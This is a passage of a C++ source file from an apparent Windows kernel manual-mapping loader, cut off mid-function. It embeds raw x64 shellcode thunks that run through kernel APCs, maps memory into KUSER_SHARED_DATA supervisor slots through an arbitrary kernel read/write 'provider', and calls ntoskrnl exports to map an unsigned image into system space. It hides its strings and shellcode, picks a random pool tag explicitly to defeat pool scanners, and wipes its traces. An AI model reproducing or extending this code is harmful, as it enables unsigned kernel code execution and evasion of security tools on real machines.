// ---------------------------------------------------------------------------
// mapload/mapper/kmap.cpp - transient boot trampoline and SEC_IMAGE view.
//
// Locked loader pages hold position-independent kernel thunks mapped RX/RW in
// KUSER_SHARED_DATA supervisor slots only during setup and normal teardown.
// The loader's own thread KAPC invokes them: a PASSIVE_LEVEL NormalRoutine for
// section mapping, page warming, unmapping, and API calls that may block, and
// (non-job builds only) an APC_LEVEL KernelRoutine for nonpaged pool calls.
// The trampoline is unmapped before the job batch runs. Entry bootstrap, KAPC
// and status state live in the mapped image view's private writable section
// page; the config/API block stays in loader memory and its user VA is handed
// to the entry KAPC inside the entry shot. The job image is a SEC_IMAGE
// section mapped into system space;
// normal teardown unmaps it synchronously, while hard-kill leaves the view
// until a next-run sweep or reboot.
//
// MAPLOAD_JOB_ONLY builds have no pool-backed mappings: the job path uses only
// the section view and the boot window, so the pool allocation/deferred-free
// helpers and the APC_LEVEL thunk are compiled out.
// ---------------------------------------------------------------------------
#include "kmap.h"
#include "../provider/provider.h"
#include "../controller/controller.h"
#include "../controller/inhouse_ntdll.h"
#include "../controller/inhouse_system.h"
#include "../controller/pure.h"
#include "runner.h"

#include <cstddef>
#include <cstring>
#include <vector>

namespace mapload { namespace kmap {

namespace {

static void LogSectionUnmapFailed()
{
    MAPLOAD_LOGF("[-] kmap: section view unmap failed");
}

constexpr uint32_t kRetRva = 0x100;
constexpr uint32_t kPassiveRva = 0x110;
constexpr uint32_t kTouchRva = 0x1A0;
constexpr uint64_t kCfgFnOff = 0x100;
constexpr uint64_t kCfgResultOff = 0x128;
constexpr uint64_t kObjOff = 0x180;
constexpr uint64_t kBaseOff = 0x188;
constexpr uint64_t kSizeOff = 0x190;
#ifndef MAPLOAD_JOB_ONLY
constexpr uint32_t kThunkRva = 0x10;
// Per-run pool tag derived from runtime state so pool scanners cannot key on
// a fixed allocation tag.
uint32_t g_poolTag = 0;

// Position-independent KAPC KernelRoutine shellcode: reads control block at
// *SystemArgument1, calls *(u64*)(cfg+0x100) with six u64 args at +0x108..,
// stores the u64 return at +0x128 and writes 0 (or 0xC0000001) to
// *SystemArgument2 status.
constexpr uint8_t kKernelThunk[] = {
    0x56, 0x57, 0x48, 0x83, 0xec, 0x38, 0x48, 0x8b, 0x74, 0x24, 0x70, 0x48, 0x85, 0xd2, 0x74, 0x07,
    0x48, 0xc7, 0x02, 0x00, 0x00, 0x00, 0x00, 0x4d, 0x85, 0xc0, 0x74, 0x07, 0x49, 0xc7, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x4d, 0x85, 0xc9, 0x74, 0x67, 0x49, 0x8b, 0x39, 0x48, 0x85, 0xff, 0x74, 0x5f,
    0x4c, 0x8b, 0x97, 0x00, 0x01, 0x00, 0x00, 0x4d, 0x85, 0xd2, 0x74, 0x53, 0x48, 0x8b, 0x8f, 0x08,
    0x01, 0x00, 0x00, 0x48, 0x8b, 0x97, 0x10, 0x01, 0x00, 0x00, 0x4c, 0x8b, 0x87, 0x18, 0x01, 0x00,
    0x00, 0x4c, 0x8b, 0x8f, 0x20, 0x01, 0x00, 0x00, 0x48, 0x8b, 0x87, 0x30, 0x01, 0x00, 0x00, 0x48,
    0x89, 0x44, 0x24, 0x20, 0x48, 0x8b, 0x87, 0x38, 0x01, 0x00, 0x00, 0x48, 0x89, 0x44, 0x24, 0x28,
    0x41, 0xff, 0xd2, 0x48, 0x89, 0x87, 0x28, 0x01, 0x00, 0x00, 0x48, 0x85, 0xf6, 0x74, 0x0e, 0x48,
    0x8b, 0x06, 0x48, 0x85, 0xc0, 0x74, 0x06, 0xc7, 0x00, 0x00, 0x00, 0x00, 0x00, 0xeb, 0x13, 0x48,
    0x85, 0xf6, 0x74, 0x0e, 0x48, 0x8b, 0x06, 0x48, 0x85, 0xc0, 0x74, 0x06, 0xc7, 0x00, 0x01, 0x00,
    0x00, 0xc0, 0x48, 0x83, 0xc4, 0x38, 0x5f, 0x5e, 0xc3,
};
#endif

// KAPC NormalRoutine shellcode: called at PASSIVE_LEVEL with
// SystemArgument1 = control block VA (rdx) and SystemArgument2 = status word VA
// (r8). Calls *(u64*)(cfg+0x100) with six u64 args at +0x108..+0x138, stores
// the u64 return at +0x128, and writes 0 (or 0xC0000001) to the status word.
constexpr uint8_t kPassiveThunk[] = {
    0x56, 0x57, 0x48, 0x83, 0xec, 0x38, 0x48, 0x89, 0xd7, 0x4c, 0x89, 0xc6, 0x48, 0x85, 0xff, 0x74,
    0x57, 0x4c, 0x8b, 0x97, 0x00, 0x01, 0x00, 0x00, 0x4d, 0x85, 0xd2, 0x74, 0x4b, 0x48, 0x8b, 0x8f,
    0x08, 0x01, 0x00, 0x00, 0x48, 0x8b, 0x97, 0x10, 0x01, 0x00, 0x00, 0x4c, 0x8b, 0x87, 0x18, 0x01,
    0x00, 0x00, 0x4c, 0x8b, 0x8f, 0x20, 0x01, 0x00, 0x00, 0x48, 0x8b, 0x87, 0x30, 0x01, 0x00, 0x00,
    0x48, 0x89, 0x44, 0x24, 0x20, 0x48, 0x8b, 0x87, 0x38, 0x01, 0x00, 0x00, 0x48, 0x89, 0x44, 0x24,
    0x28, 0x41, 0xff, 0xd2, 0x48, 0x89, 0x87, 0x28, 0x01, 0x00, 0x00, 0x48, 0x85, 0xf6, 0x74, 0x13,
    0xc7, 0x06, 0x00, 0x00, 0x00, 0x00, 0xeb, 0x0b, 0x48, 0x85, 0xf6, 0x74, 0x06, 0xc7, 0x06, 0x01,
    0x00, 0x00, 0xc0, 0x48, 0x83, 0xc4, 0x38, 0x5f, 0x5e, 0xc3,
};

// PASSIVE_LEVEL page warm-up routine: (base=rcx, pages=rdx, write=r8).
// Reads one byte per page and, when write is non-zero, writes the same byte
// back so image-section pages are resident and writable before driver entry runs.
constexpr uint8_t kTouchThunk[] = {
    0x48, 0x85, 0xd2, 0x74, 0x29, 0x4d, 0x85, 0xc0, 0x75, 0x11, 0x8a, 0x01, 0x48, 0x81, 0xc1, 0x00,
    0x10, 0x00, 0x00, 0x48, 0xff, 0xca, 0x75, 0xf2, 0x31, 0xc0, 0xc3, 0x8a, 0x01, 0x88, 0x01, 0x48,
    0x81, 0xc1, 0x00, 0x10, 0x00, 0x00, 0x48, 0xff, 0xca, 0x75, 0xf0, 0x31, 0xc0, 0xc3, 0x31, 0xc0,
    0xc3,
};

#ifndef MAPLOAD_JOB_ONLY
static_assert(kThunkRva + sizeof(kKernelThunk) <= kRetRva, "boot thunk overlap");
#endif
static_assert(kRetRva + 1 <= kPassiveRva, "boot thunk overlap");
static_assert(kPassiveRva + sizeof(kPassiveThunk) <= kTouchRva, "boot thunk overlap");
static_assert(kTouchRva + sizeof(kTouchThunk) <= 0x1000, "boot page overflow");
static_assert(kCfgFnOff + 0x40 <= kObjOff, "CallBlock overlaps section outputs");
static_assert(kSizeOff + sizeof(uint64_t) <= 0x1000, "section outputs overflow config page");

#ifndef MAPLOAD_JOB_ONLY
struct Entry
{
    uint64_t Kva;      // KUSER supervisor alias for execution/access
    uint64_t PoolVa;   // ntoskrnl nonpaged pool allocation
    size_t Size;
    uint32_t Pages;
    bool Active;
};

Entry g_entries[8];

uint64_t g_deferredFree[16] = {};
uint32_t g_deferredCount = 0;
uint64_t g_fnAlloc = 0;
uint64_t g_fnFree = 0;
#endif

uint64_t g_ntBase = 0;
uint64_t g_pendingNtBase = 0;
void* g_bootUser = nullptr;
uint64_t g_bootPas[2] = {};
uint64_t g_bootKva = 0;
bool g_kernelPoolReady = false;
uint64_t g_fnObRef = 0;
uint64_t g_fnMapView = 0;
uint64_t g_fnUnmapView = 0;
uint64_t g_fnDeref = 0;
uint64_t g_secImageBase = 0;
uint64_t g_secImageViewSize = 0;

// Map the boot KUSER window on demand so its supervisor slots stay absent until
// a kernel thunk call is actually required.
bool EnsureBootWindowMapped()
{
    if (g_bootKva) return true;
    if (!g_kernelPoolReady || !g_bootUser || !g_bootPas[0] || !g_bootPas[1])
        return false;
    auto* p = ProviderPick();
    if (!p || !p->MapKernelPages) return false;
    const uint8_t bootModes[2] = {0, 1};
    g_bootKva = p->MapKernelPages(g_bootPas, 2, bootModes);
    return g_bootKva != 0;
}

struct CallBlock
{
    uint64_t Fn;
    uint64_t Args[4];
    uint64_t Result;
    uint64_t Extra[2];
};
static_assert(sizeof(CallBlock) == 0x40, "call block layout");
static_assert(offsetof(CallBlock, Result) == kCfgResultOff - kCfgFnOff,
              "result offset");
static_assert(offsetof(CallBlock, Extra) == 0x30, "extra args offset");

void BuildCallBlock(uint8_t* cfg, uint64_t fn, uint64_t a0, uint64_t a1,
                    uint64_t a2, uint64_t a3, uint64_t a4, uint64_t a5)
{
    CallBlock block{};
    block.Fn = fn;
    block.Args[0] = a0;
    block.Args[1] = a1;
    block.Args[2] = a2;
    block.Args[3] = a3;
    block.Extra[0] = a4;
    block.Extra[1] = a5;
    std::memcpy(cfg + kCfgFnOff, &block, sizeof(block));
}

#ifndef MAPLOAD_JOB_ONLY
bool CallWithBoot(IProvider* p, uint64_t bootKva, void* bootUser,
                  uint64_t fn, uint64_t a0, uint64_t a1, uint64_t a2,
                  uint64_t a3, uint64_t* result, uint64_t a4 = 0,
                  uint64_t a5 = 0)
{
    if (!p || !bootKva || !bootUser) return false;
    uint8_t* cfg = static_cast<uint8_t*>(bootUser) + 0x1000;
    BuildCallBlock(cfg, fn, a0, a1, a2, a3, a4, a5);
    unsigned long long status = 0xC0000001ull;
    if (!runner::CallEntryApc(bootKva + kThunkRva, 0, bootKva + 0x1000,
                              g_ntBase, &status, cfg))
        return false;
    if (result)
    {
        std::memcpy(result, cfg + kCfgResultOff, sizeof(uint64_t));
    }
    return true;
}
#endif

bool CallWithBootPassive(IProvider* p, uint64_t bootKva, void* bootUser,
                         uint64_t fn, uint64_t a0, uint64_t a1, uint64_t a2,
                         uint64_t a3, uint64_t* result, uint64_t a4 = 0,
                         uint64_t a5 = 0)
{
    if (!p || !bootKva || !bootUser) return false;
    uint8_t* cfg = static_cast<uint8_t*>(bootUser) + 0x1000;
    BuildCallBlock(cfg, fn, a0, a1, a2, a3, a4, a5);
    unsigned long long status = 0xC0000001ull;
    if (!runner::CallEntryApc(bootKva + kRetRva, bootKva + kPassiveRva,
                              bootKva + 0x1000, g_ntBase, &status, cfg))
        return false;
    if (result)
    {
        std::memcpy(result, cfg + kCfgResultOff, sizeof(uint64_t));
    }
    return true;
}

#ifndef MAPLOAD_JOB_ONLY
bool KernelCall(uint64_t fn, uint64_t a0, uint64_t a1, uint64_t a2,
                uint64_t a3, uint64_t* result)
{
    if (!g_kernelPoolReady || !g_bootUser) return false;
    if (!EnsureBootWindowMapped()) return false;
    auto* p = ProviderPick();
    if (!p) return false;
    return CallWithBoot(p, g_bootKva, g_bootUser, fn, a0, a1, a2, a3, result);
}

uint64_t PoolAlloc(size_t bytes)
{
    if (!bytes || bytes > 0x100000) return 0;
    const uint64_t size = (static_cast<uint64_t>(bytes) + 0xFFF) & ~0xFFFull;
    uint64_t result = 0;
    if (!KernelCall(g_fnAlloc, 0x200 /* NonPagedPoolNx */, size, g_poolTag, 0,
                    &result))
        return 0;
    return result;
}

bool PoolFree(uint64_t poolVa)
{
    if (!poolVa) return true;
    uint64_t ignored = 0;
    return KernelCall(g_fnFree, poolVa, g_poolTag, 0, 0, &ignored);
}

void AddDeferredFree(uint64_t poolVa)
{
    if (!poolVa) return;
    for (uint32_t i = 0; i < g_deferredCount; ++i)
        if (g_deferredFree[i] == poolVa) return;
    if (g_deferredCount < 16)
    {
        g_deferredFree[g_deferredCount++] = poolVa;
        return;
    }
    PoolFree(poolVa);
}
#endif

bool EnsureImageSectionApis()
{
    if (g_fnObRef && g_fnMapView && g_fnUnmapView && g_fnDeref) return true;
    MAPLOAD_DECODE_STR(obRefName, "ObReferenceObjectByHandle");
    MAPLOAD_DECODE_STR(mapViewName, "MmMapViewInSystemSpace");
    MAPLOAD_DECODE_STR(unmapViewName, "MmUnmapViewInSystemSpace");
    MAPLOAD_DECODE_STR(derefName, "ObfDereferenceObject");
    MAPLOAD_DECODE_STR(derefAltName, "ObDereferenceObject");
    if (!runner::ResolveNtosExport(g_ntBase, obRefName, &g_fnObRef) || !g_fnObRef) return false;
    if (!runner::ResolveNtosExport(g_ntBase, mapViewName, &g_fnMapView) || !g_fnMapView) return false;
    if (!runner::ResolveNtosExport(g_ntBase, unmapViewName, &g_fnUnmapView) || !g_fnUnmapView) return false;
    if (!runner::ResolveNtosExport(g_ntBase, derefName, &g_fnDeref) || !g_fnDeref)
    {
        if (!runner::ResolveNtosExport(g_ntBase, derefAltName, &g_fnDeref)) g_fnDeref = 0;
    }
    return g_fnDeref != 0;
}

#ifndef MAPLOAD_JOB_ONLY
Entry* Find(uint64_t kva)
{
    for (Entry& E : g_entries)
        if (E.Active && E.Kva == kva) return &E;
    return nullptr;
}

bool WipeKernelAlias(IProvider* provider, uint64_t kva, size_t size)
{
    if (!provider || !provider->WriteVA)
    {
        MAPLOAD_LOGF("[-] kmap: failed");
        return false;
    }
    uint8_t zeros[0x1000] = {};
    size_t off = 0;
    while (off < size)
    {
        size_t chunk = size - off;
        if (chunk > sizeof(zeros)) chunk = sizeof(zeros);
        if (!provider->WriteVA(kva + off, zeros, static_cast<uint32_t>(chunk)))
        {
            MAPLOAD_LOGF("[-] kmap: failed");
            return false;
        }
        off += chunk;
    }
    return true;
}
#endif

} // namespace

void SetKernelBase(uint64_t ntoskrnlBase)
{
    g_pendingNtBase = ntoskrnlBase;
}

bool MapSectionInSystemSpace(void* sectionHandle, uint64_t* outBase,
                             uint64_t* outSize)
{
    if (!sectionHandle || !outBase || !outSize) return false;
    *outBase = 0;
    *outSize = 0;
    if (!g_kernelPoolReady || !g_bootUser || g_secImageBase)
        return false;
    if (!EnsureImageSectionApis()) return false;
    if (!EnsureBootWindowMapped()) return false;
    auto* p = ProviderPick();
    if (!p) return false;
    uint8_t* cfgUser = static_cast<uint8_t*>(g_bootUser) + 0x1000;
    const uint64_t cfgKva = g_bootKva + 0x1000;
    auto WipeOutputs = [&]() { std::memset(cfgUser + kObjOff, 0, 0x18); };
    WipeOutputs();

    uint64_t result = 0;
    const bool ObRefOk = CallWithBootPassive(
        p, g_bootKva, g_bootUser, g_fnObRef,
        static_cast<uint64_t>(reinterpret_cast<uintptr_t>(sectionHandle)),
        0x0Du /* SECTION_QUERY|MAP_READ|MAP_EXECUTE */, 0, 0,
        &result, cfgKva + kObjOff, 0);
    if (!ObRefOk || static_cast<int32_t>(result) < 0)
    {
        WipeOutputs();
        return false;
    }
    uint64_t object = 0;
    std::memcpy(&object, cfgUser + kObjOff, 8);
    if (!object)
    {
        WipeOutputs();
        return false;
    }

    uint64_t base = 0, size = 0;
    result = 0;
    bool ok = CallWithBootPassive(p, g_bootKva, g_bootUser, g_fnMapView, object,
                                  cfgKva + kBaseOff, cfgKva + kSizeOff, 0,
                                  &result);
    if (p->InvalidateCache) p->InvalidateCache();
    if (ok && static_cast<int32_t>(result) < 0) ok = false;
    if (ok)
    {
        std::memcpy(&base, cfgUser + kBaseOff, 8);
        std::memcpy(&size, cfgUser + kSizeOff, 8);
        if (!base || !size) ok = false;
    }
    uint64_t ignored = 0;
    CallWithBootPassive(p, g_bootKva, g_bootUser, g_fnDeref, object, 0, 0, 0,
                        &ignored);
    WipeOutputs();
    if (!ok) return false;
    g_secImageBase = base;
    g_secImageViewSize = size;
    *outBase = base;
    *outSize = size;
    return true;
}

// Unmap the current SEC_IMAGE view using an already-mapped boot window. The
// caller owns the boot window and decides when to unmap it.
bool UnmapSectionViewWithBoot(IProvider* p, uint64_t bootKva)
{
    if (!p || !bootKva || !g_bootUser || !g_fnUnmapView)
    {
        LogSectionUnmapFailed();
        return false;
    }

    uint64_t result = 0;
    const bool Called = CallWithBootPassive(p, bootKva, g_bootUser,
                                            g_fnUnmapView, g_secImageBase, 0,
                                            0, 0, &result);
    if (p->InvalidateCache) p->InvalidateCache();
    if (!Called || static_cast<int32_t>(result) < 0)
    {
        LogSectionUnmapFailed();
        return false;
    }
    g_secImageBase = 0;
    g_secImageViewSize = 0;
    return true;
}

bool ReleaseSectionView()
{
    if (!g_secImageBase) return true;
    if (!g_kernelPoolReady || !g_bootUser || !g_fnUnmapView) return false;
    auto* p = ProviderPick();
    if (!p) return false;

    uint64_t bootKva = g_bootKva;
    bool Remapped = false;
    if (!bootKva && p->MapKernelPages && g_bootPas[0] && g_bootPas[1])
    {
        const uint8_t bootModes[2] = {0, 1};
        bootKva = p->MapKernelPages(g_bootPas, 2, bootModes);
        Remapped = bootKva != 0;
    }
    if (!bootKva)
    {
        LogSectionUnmapFailed();
        return false;
    }

    const bool Ok = UnmapSectionViewWithBoot(p, bootKva);
    if (Remapped && p->UnmapKernelPages) p->UnmapKernelPages(bootKva, 2);
    if (Remapped)
    {
        volatile uint8_t* cfg = static_cast<volatile uint8_t*>(g_bootUser) + 0x1000;
        for (size_t i = 0; i < 0x1000; ++i) cfg[i] = 0;
    }
    return Ok;
}

bool IsSystemView(uint64_t kva)
{
    return kva && kva == g_secImageBase;
}

// Write into the currently mapped system view through the provider VA path.
// Callers select a private writable image page; bounds are checked against the
// recorded view range so a stale base fails closed.
bool WriteView(uint64_t kva, const void* data, size_t size)
{
    if (!g_secImageBase || !data || !size || size > 0xFFFFFFFFull) return false;
    if (kva < g_secImageBase) return false;
    const uint64_t off = kva - g_secImageBase;
    if (off > g_secImageViewSize || size > g_secImageViewSize - off) return false;
    auto* p = ProviderPick();
    if (!p || !p->WriteVA) return false;
    return p->WriteVA(kva, data, static_cast<uint32_t>(size)) != FALSE;
}

// Unmap a system-space image view left by a previous hard-killed run. The boot
// PASSIVE trampoline is live only during setup/teardown; callers use this
// before mapping the current view. Status is the 32-bit NTSTATUS returned by
// MmUnmapViewInSystemSpace through the control block.
bool UnmapOrphanSystemView(uint64_t base, uint64_t* outStatus)
{
    if (outStatus) *outStatus = 0xC0000001ull;
    if (!base || (base & 0xFFF) || (base >> 47) != 0x1FFFF) return false;
    if (!g_kernelPoolReady || !g_bootUser) return false;
    if (base == g_secImageBase) return false;
    if (!EnsureImageSectionApis() || !g_fnUnmapView) return false;
    if (!EnsureBootWindowMapped()) return false;
    auto* p = ProviderPick();
    if (!p) return false;

    uint64_t result = 0;
    const bool called = CallWithBootPassive(p, g_bootKva, g_bootUser,
                                            g_fnUnmapView, base, 0, 0, 0,
                                            &result);
    if (p->InvalidateCache) p->InvalidateCache();
    if (outStatus) *outStatus = result;
    return called && static_cast<int32_t>(result) >= 0;
}

bool TouchKernelPages(uint64_t base, uint32_t pages, bool write)
{
    if (!base || !pages || !g_kernelPoolReady || !g_bootUser)
        return false;
    if (!EnsureBootWindowMapped()) return false;
    auto* p = ProviderPick();
    if (!p) return false;
    uint64_t ignored = 0;
    return CallWithBootPassive(p, g_bootKva, g_bootUser, g_bootKva + kTouchRva,
                               base, pages, write ? 1 : 0, 0, &ignored);
}

bool InitKernelPool(uint64_t ntoskrnlBase)
{
    if (g_kernelPoolReady) return true;
    if (!ntoskrnlBase) ntoskrnlBase = g_pendingNtBase;
    if (!ntoskrnlBase)
    {
        char name[MAX_PATH] = {};
        uint64_t base = 0;
        if (!inh::FindKernelModule(name, sizeof(name), &base, nullptr) || !base)
            return false;
        ntoskrnlBase = base;
    }
    g_ntBase = ntoskrnlBase;
#ifndef MAPLOAD_JOB_ONLY
    {
        const uint64_t Ticks = CurrentTicks();
        uint32_t Tag = static_cast<uint32_t>(
            Ticks ^ (Ticks >> 32) ^ reinterpret_cast<uintptr_t>(&g_poolTag));
        if (Tag < 0x10000u) Tag = Tag * 0x9E3779B1u + 0x85EBCA6Bu;
        if (!Tag) Tag = 0x9E3779B9u;
        g_poolTag = Tag;
    }
#endif

    auto* p = ProviderPick();
    if (!p || !p->BootPages || !p->MapKernelPages ||
        !p->UnmapKernelPages ||
#ifndef MAPLOAD_JOB_ONLY
        !p->TranslateVA ||
#endif
        !p->WriteVA || !p->ReadVA)
        return false;

#ifndef MAPLOAD_JOB_ONLY
    MAPLOAD_DECODE_STR(allocName, "ExAllocatePoolWithTag");
    MAPLOAD_DECODE_STR(freeName, "ExFreePoolWithTag");
    if (!runner::ResolveNtosExport(ntoskrnlBase, allocName, &g_fnAlloc) ||
        !g_fnAlloc)
        return false;
    if (!runner::ResolveNtosExport(ntoskrnlBase, freeName, &g_fnFree) ||
        !g_fnFree)
        return false;
#endif

    void* boot = nullptr;
    uint64_t bootPas[2] = {};
    if (!p->BootPages(&boot, bootPas) || !boot || !bootPas[0] || !bootPas[1])
        return false;
    {
#ifndef MAPLOAD_JOB_ONLY
        static constexpr auto kBootThunkEnc = obf::MakeBytes(kKernelThunk);
        uint8_t bootThunk[sizeof(kKernelThunk)] = {};
        kBootThunkEnc.Decode(bootThunk);
        std::memcpy(static_cast<uint8_t*>(boot) + kThunkRva, bootThunk,
                    sizeof(bootThunk));
#endif
        static constexpr auto kPassiveThunkEnc = obf::MakeBytes(kPassiveThunk);
        uint8_t passiveThunk[sizeof(kPassiveThunk)] = {};
        kPassiveThunkEnc.Decode(passiveThunk);
        std::memcpy(static_cast<uint8_t*>(boot) + kPassiveRva, passiveThunk,
                    sizeof(passiveThunk));
        static constexpr auto kTouchThunkEnc = obf::MakeBytes(kTouchThunk);
        uint8_t touchThunk[sizeof(kTouchThunk)] = {};
        kTouchThunkEnc.Decode(touchThunk);
        std::memcpy(static_cast<uint8_t*>(boot) + kTouchRva, touchThunk,
                    sizeof(touchThunk));
        static_cast<uint8_t*>(boot)[kRetRva] = 0xC3;
    }
    g_bootUser = boot;
    g_bootPas[0] = bootPas[0];
    g_bootPas[1] = bootPas[1];
    // The KUSER window is mapped on first use by EnsureBootWindowMapped.
    g_bootKva = 0;
    g_kernelPoolReady = true;
    MAPLOAD_LOGF("[+] kmap: kernel pool ready");
    return true;
}

void SealSetup()
{
    if (g_bootKva)
    {
        auto* p = ProviderPick();
        if (p && p->UnmapKernelPages) p->UnmapKernelPages(g_bootKva, 2);
        g_bootKva = 0;
    }
    if (g_bootUser)
    {
        volatile uint8_t* cfg = static_cast<volatile uint8_t*>(g_bootUser) + 0x1000;
        for (size_t i = 0; i < 0x1000; ++i) cfg[i] = 0;
    }
}

#ifdef MAPLOAD_JOB_ONLY
bool ShutdownPool(bool* outViewReleased)
{
    if (outViewReleased) *outViewReleased = (g_secImageBase == 0);
    if (!g_kernelPoolReady) return true;

    auto* p = ProviderPick();
    if (!p) return false;

    uint64_t bootKva = g_bootKva;
    bool bootRemapped = false;
    if (g_secImageBase && !bootKva)
    {
        if (!p->MapKernelPages || !g_bootPas[0] || !g_bootPas[1] || !g_bootUser)
        {
            LogSectionUnmapFailed();
            return false;
        }
        const uint8_t bootModes[2] = {0, 1};
        bootKva = p->MapKernelPages(g_bootPas, 2, bootModes);
        if (!bootKva)
        {
            LogSectionUnmapFailed();
            return false;
        }
        bootRemapped = true;
    }

    // Drop only the temporary remap on failure; an already-mapped setup window
    // (g_bootKva != 0) and the section view state stay intact for retry.
    auto DropRemappedBoot = [&]()
    {
        if (!bootRemapped || !bootKva) return;
        if (p->UnmapKernelPages) p->UnmapKernelPages(bootKva, 2);
        if (g_bootUser)
        {
            volatile uint8_t* cfg = static_cast<volatile uint8_t*>(g_bootUser) + 0x1000;
            for (size_t i = 0; i < 0x1000; ++i) cfg[i] = 0;
        }
    };

    // The view page is private image memory, not a pool allocation: unmapping
    // the view discards it.
    if (g_secImageBase)
    {
        if (!UnmapSectionViewWithBoot(p, bootKva))
        {
            DropRemappedBoot();
            return false;
        }
        if (outViewReleased) *outViewReleased = true;
    }

    // All kernel work is done. Release the boot window once and wipe the two
    // boot pages. The provider owns the locked page group (source + boot) and
    // wipes, unlocks and frees it during provider shutdown.
    if (bootKva && p->UnmapKernelPages)
        p->UnmapKernelPages(bootKva, 2);
    if (g_bootUser)
    {
        volatile uint8_t* bytes = static_cast<volatile uint8_t*>(g_bootUser);
        for (size_t i = 0; i < 0x2000; ++i) bytes[i] = 0;
    }

    g_bootUser = nullptr;
    g_bootPas[0] = 0;
    g_bootPas[1] = 0;
    g_bootKva = 0;
    g_kernelPoolReady = false;
    g_fnObRef = 0;
    g_fnMapView = 0;
    g_fnUnmapView = 0;
    g_fnDeref = 0;
    g_secImageBase = 0;
    g_secImageViewSize = 0;
    return true;
}
#else
bool ShutdownPool(bool* outViewReleased)
{
    if (outViewReleased) *outViewReleased = (g_secImageBase == 0);
    if (!g_kernelPoolReady) return true;

    auto* p = ProviderPick();
    if (!p) return false;

    bool NeedBoot = (g_secImageBase != 0) || (g_deferredCount != 0);
    if (!NeedBoot)
    {
        for (const Entry& E : g_entries)
            if (E.Active) { NeedBoot = true; break; }
    }

    uint64_t bootKva = g_bootKva;
    bool bootRemapped = false;
    if (NeedBoot && !bootKva)
    {
        if (!p->MapKernelPages || !g_bootPas[0] || !g_bootPas[1] || !g_bootUser)
        {
            if (g_secImageBase) LogSectionUnmapFailed();
            else MAPLOAD_LOGF("[-] kmap: failed");
            return false;
        }
        const uint8_t bootModes[2] = {0, 1};
        bootKva = p->MapKernelPages(g_bootPas, 2, bootModes);
        if (!bootKva)
        {
            if (g_secImageBase) LogSectionUnmapFailed();
            else MAPLOAD_LOGF("[-] kmap: failed");
            return false;
        }
        bootRemapped = true;
    }

    // Drop only the temporary remap on failure; an already-mapped setup window
    // (g_bootKva != 0) and all pending view/entry state stay intact for retry.
    auto DropRemappedBoot = [&]()
    {
        if (!bootRemapped || !bootKva) return;
        if (p->UnmapKernelPages) p->UnmapKernelPages(bootKva, 2);
        if (g_bootUser)
        {
            volatile uint8_t* cfg = static_cast<volatile uint8_t*>(g_bootUser) + 0x1000;
            for (size_t i = 0; i < 0x1000; ++i) cfg[i] = 0;
        }
    };

    // The view page is private image memory, not a pool allocation: unmapping
    // the view discards it. One PASSIVE boot KAPC unmaps the view when no
    // other tracked state needs the boot window.
    if (g_secImageBase)
    {
        if (!UnmapSectionViewWithBoot(p, bootKva))
        {
            DropRemappedBoot();
            return false;
        }
        if (outViewReleased) *outViewReleased = true;
    }

    // Wipe every active pool-backed mapping before changing ownership state; a
    // failed wipe preserves the active entries for a retry.
    for (Entry& E : g_entries)
    {
        if (!E.Active) continue;
        if (!WipeKernelAlias(p, E.Kva, E.Size))
        {
            DropRemappedBoot();
            return false;
        }
    }

    for (Entry& E : g_entries)
    {
        if (!E.Active) continue;
        if (p->UnmapKernelPages) p->UnmapKernelPages(E.Kva, E.Pages);
        AddDeferredFree(E.PoolVa);
        E = Entry{};
    }

    if (g_deferredCount)
    {
        if (!bootKva || !g_bootUser || !g_fnFree)
        {
            MAPLOAD_LOGF("[-] kmap: failed");
            DropRemappedBoot();
            return false;
        }
        uint32_t remaining = 0;
        bool freeFailed = false;
        for (uint32_t i = 0; i < g_deferredCount; ++i)
        {
            const uint64_t poolVa = g_deferredFree[i];
            if (!poolVa) continue;
            if (CallWithBoot(p, bootKva, g_bootUser, g_fnFree, poolVa, g_poolTag,
                             0, 0, nullptr))
                continue;
            g_deferredFree[remaining++] = poolVa;
            freeFailed = true;
        }
        for (uint32_t i = remaining; i < 16; ++i) g_deferredFree[i] = 0;
        g_deferredCount = remaining;
        if (freeFailed)
        {
            MAPLOAD_LOGF("[-] kmap: failed");
            DropRemappedBoot();
            return false;
        }
    }

    // All kernel work is done. Release the boot window once and wipe the two
    // boot pages. The provider owns the locked page group (source + boot) and
    // wipes, unlocks and frees it during provider shutdown.
    if (bootKva && p->UnmapKernelPages)
        p->UnmapKernelPages(bootKva, 2);
    if (g_bootUser)
    {
        volatile uint8_t* bytes = static_cast<volatile uint8_t*>(g_bootUser);
        for (size_t i = 0; i < 0x2000; ++i) bytes[i] = 0;
    }

    g_bootUser = nullptr;
    g_bootPas[0] = 0;
    g_bootPas[1] = 0;
    g_bootKva = 0;
    for (uint32_t i = 0; i < 16; ++i) g_deferredFree[i] = 0;
    g_deferredCount = 0;
    g_kernelPoolReady = false;
    g_fnAlloc = 0;
    g_fnFree = 0;
    g_fnObRef = 0;
    g_fnMapView = 0;
    g_fnUnmapView = 0;
    g_fnDeref = 0;
    g_secImageBase = 0;
    g_secImageViewSize = 0;
    return true;
}
#endif

#ifndef MAPLOAD_JOB_ONLY
bool Alloc(size_t size, void** user, uint64_t* kva, const uint8_t* modes)
{
    if (!user || !kva || !size) return false;
    *user = nullptr;
    *kva = 0;
    if (!g_kernelPoolReady) return false;

    if (size > 0x100000) return false;
    const uint32_t pages = static_cast<uint32_t>((size + 0xFFF) / 0x1000);
    if (!pages) return false;
    if (modes)
    {
        for (uint32_t i = 0; i < pages; ++i)
            if (modes[i] > 2) return false;
    }

    auto* provider = ProviderPick();
    if (!provider || !provider->TranslateVA || !provider->MapKernelPages ||
        !provider->UnmapKernelPages || !provider->WriteVA)
    {
        MAPLOAD_LOGF("[-] kmap: failed");
        return false;
    }

    const size_t allocSize = static_cast<size_t>(pages) * 0x1000;
    const uint64_t poolVa = PoolAlloc(allocSize);
    if (!poolVa || (poolVa & 0xFFF))
    {
        MAPLOAD_LOGF("[-] kmap: failed");
        return false;
    }

    std::vector<uint64_t> pas(pages, 0);
    for (uint32_t i = 0; i < pages; ++i)
    {
        uint64_t pa = 0;
        if (!provider->TranslateVA(poolVa + static_cast<uint64_t>(i) * 0x1000,
                                   &pa) || !pa)
        {
            MAPLOAD_LOGF("[-] kmap: failed");
            PoolFree(poolVa);
            return false;
        }
        pas[i] = pa;
    }

    const uint64_t base = provider->MapKernelPages(pas.data(), pages, modes);
    if (!base)
    {
        MAPLOAD_LOGF("[-] kmap: failed");
        PoolFree(poolVa);
        return false;
    }

    for (Entry& E : g_entries)
    {
        if (E.Active) continue;
        E.Kva = base;
        E.PoolVa = poolVa;
